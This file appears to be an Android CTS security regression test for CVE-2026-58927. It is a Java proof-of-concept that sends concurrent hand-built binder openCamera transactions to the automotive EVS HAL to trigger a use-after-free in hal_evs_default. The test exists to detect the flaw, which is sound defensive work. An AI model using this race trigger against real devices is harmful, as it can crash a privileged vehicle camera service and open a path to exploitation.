/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.cve_2026_58927;

import static org.junit.Assume.assumeNotNull;

import android.os.IBinder;
import android.os.Parcel;
import androidx.test.runner.AndroidJUnit4;
import java.lang.reflect.Method;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.Future;
import java.util.concurrent.TimeUnit;
import org.junit.Test;
import org.junit.runner.RunWith;

@RunWith(AndroidJUnit4.class)
public class DeviceTest {

  @Test
  public void testPoc() throws Exception {
    Class<?> smClass = Class.forName("android.os.ServiceManager");
    Method getService = smClass.getMethod("getService", String.class);
    // The EVS HAL daemon (hal_evs_default) registers directly on the hw/0 instance
    IBinder enumerator =
        (IBinder) getService.invoke(null, "android.hardware.automotive.evs.IEvsEnumerator/hw/0");
    assumeNotNull("EVS HAL not available", enumerator);

    // Call getCameraList() via binder to dynamically discover the first available camera ID
    String cameraId = "mock0";
    try {
      Parcel data = Parcel.obtain();
      Parcel reply = Parcel.obtain();
      data.writeInterfaceToken("android.hardware.automotive.evs.IEvsEnumerator");
      enumerator.transact(4, data, reply, 0);
      reply.readException();
      int size = reply.readInt();
      if (size > 0) {
        reply.readInt(); // elementSize injected by NDK AIDL parcelable writer
        cameraId = reply.readString(); // ID is the first field of the CameraDesc parcelable
      }
      data.recycle();
      reply.recycle();
    } catch (Exception e) {
      // Ignore and gracefully fallback to "mock0"
    }

    final int NUM_THREADS = 10;
    final int NUM_ITERATIONS = 100;
    ExecutorService executor = Executors.newFixedThreadPool(NUM_THREADS);
    List<Future<?>> futures = new ArrayList<>();
    final String finalCameraId = cameraId;

    // Spawn multiple threads calling openCamera concurrently to trigger the data race on
    // weak_ptr<EvsCameraBase> resulting in a UAF in hal_evs_default daemon.
    for (int i = 0; i < NUM_THREADS; i++) {
      futures.add(
          executor.submit(
              () -> {
                for (int j = 0; j < NUM_ITERATIONS; j++) {
                  Parcel data = Parcel.obtain();
                  Parcel reply = Parcel.obtain();
                  try {
                    data.writeInterfaceToken("android.hardware.automotive.evs.IEvsEnumerator");
                    data.writeString(finalCameraId);

                    int startPos = data.dataPosition();
                    data.writeInt(0); // Dummy size for struct payload
                    data.writeInt(1); // id
                    data.writeInt(0); // streamType (OUTPUT)
                    data.writeInt(640); // width
                    data.writeInt(480); // height
                    data.writeInt(1); // format (RGBA_8888)
                    data.writeLong(256); // usage (CAMERA_INPUT)
                    data.writeInt(0); // rotation

                    // Patch NDK AIDL struct size
                    int endPos = data.dataPosition();
                    data.setDataPosition(startPos);
                    data.writeInt(endPos - startPos - 4);
                    data.setDataPosition(endPos);

                    // Transaction code 10 = openCamera
                    enumerator.transact(10, data, reply, 0);
                    reply.readException();
                  } catch (Exception e) {
                    // Ignore specific AIDL unparceling or binder exceptions
                  } finally {
                    data.recycle();
                    reply.recycle();
                  }
                }
              }));
    }

    // Wait for all threads. If the HAL crashed due to UAF, RootSecurityTestCase's tombstone
    // analyzer will detect the daemon crash and fail the test run appropriately.
    try {
      for (Future<?> f : futures) {
        f.get(15, TimeUnit.SECONDS);
      }
    } finally {
      executor.shutdownNow();
    }
  }
}
